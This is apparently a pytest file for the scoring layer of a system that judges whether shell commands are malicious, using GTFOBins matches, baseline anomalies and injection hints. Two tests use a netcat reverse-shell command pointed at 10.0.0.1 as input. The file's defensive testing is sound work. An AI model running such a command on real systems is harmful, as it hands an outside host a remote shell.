from src.layer2.scoring import (
    compute_confidence,
    explain,
    flags_from_event,
    flags_from_baseline,
    flags_from_gtfobins,
    resolve_verdict,
)


def test_confidence_is_a_single_weighted_sum() -> None:
    assert compute_confidence(set()) == 0.5
    assert compute_confidence({"payload_exact", "baseline_anomaly"}) == 0.9
    assert compute_confidence({"payload_exact", "injection", "baseline_anomaly"}) == 1.0
    assert compute_confidence({"baseline_routine", "benign_args"}) == 0.1
    assert compute_confidence({"unknown_flag"}) == 0.5


def test_gtfobins_flags() -> None:
    assert flags_from_gtfobins({"binary_in_gtfobins": True, "known_payload_match": "exact"}, "find") == {"payload_exact"}
    assert flags_from_gtfobins({"binary_in_gtfobins": True, "known_payload_match": "partial"}, "find") == {"payload_partial"}
    shell = {"binary_in_gtfobins": True, "known_payload_match": "none", "capability": "shell", "suspicious_args": ["-exec"]}
    assert flags_from_gtfobins(shell, "find") == {"shell_args"}
    plain = {"binary_in_gtfobins": True, "known_payload_match": "none", "capability": "shell", "suspicious_args": []}
    assert flags_from_gtfobins(plain, "find /var/log") == {"benign_args"}
    assert flags_from_gtfobins({"binary_in_gtfobins": False}, "ls") == set()
    assert flags_from_gtfobins(plain, "") == set()


def test_benign_args_is_not_credited_when_layer1_saw_a_reverse_shell_pattern() -> None:
    plain = {"binary_in_gtfobins": True, "known_payload_match": "none", "capability": "shell", "suspicious_args": []}

    assert flags_from_gtfobins(plain, "nc -e /bin/sh 10.0.0.1 4444", ["network_shell_pattern"]) == set()


def test_baseline_flags() -> None:
    assert flags_from_baseline({"is_anomaly": True, "total_commands": 5}) == {"baseline_anomaly"}
    assert flags_from_baseline({"is_anomaly": True, "total_commands": 0}) == set()
    assert flags_from_baseline({"is_anomaly": False, "is_routine": True}) == {"baseline_routine"}


def test_verdict_must_agree_with_the_evidence() -> None:
    assert resolve_verdict("benign", 0.9, []) == "investigate"
    assert resolve_verdict("benign", 0.5, ["injection"]) == "investigate"
    assert resolve_verdict("malicious", 0.1, []) == "investigate"
    assert resolve_verdict("malicious", 0.9, []) == "malicious"
    assert resolve_verdict("benign", 0.4, []) == "benign"
    assert resolve_verdict("nonsense", 0.5, []) == "investigate"


def test_explain_is_generated_from_evidence() -> None:
    text = explain(["payload_exact"], 0.9, "malicious")

    assert "exactly matches" in text and "0.90" in text


def test_layer1_patterns_and_injection_are_evidence_before_any_tool_runs() -> None:
    event = {"severity_reasons": ["network_shell_pattern", "priv_esc_pattern"],
             "provenance": {"injection_hints": ["x"]}}

    assert flags_from_event(event) == ["injection", "shell_pattern", "priv_esc_pattern"]
    assert flags_from_event({}) == []
    assert compute_confidence({"shell_pattern"}) == 0.6
    assert compute_confidence({"shell_pattern", "priv_esc_pattern"}) == 0.7


def test_layer_one_patterns_start_the_evidence_and_the_score() -> None:
    from src.layer2.scoring import flags_from_event

    event = {"severity_reasons": ["network_shell_pattern", "priv_esc_pattern"], "provenance": {"injection_hints": []}}

    assert flags_from_event(event) == ["shell_pattern", "priv_esc_pattern"]
    assert compute_confidence(flags_from_event(event)) == 0.7


def test_reverse_shell_capability_gets_shell_args() -> None:
    result = {"binary_in_gtfobins": True, "known_payload_match": "none", "capability": "reverse-shell",
              "suspicious_args": ["-e sh"]}

    assert flags_from_gtfobins(result, "nc -e /bin/sh 10.0.0.1 4444") == {"shell_args"}
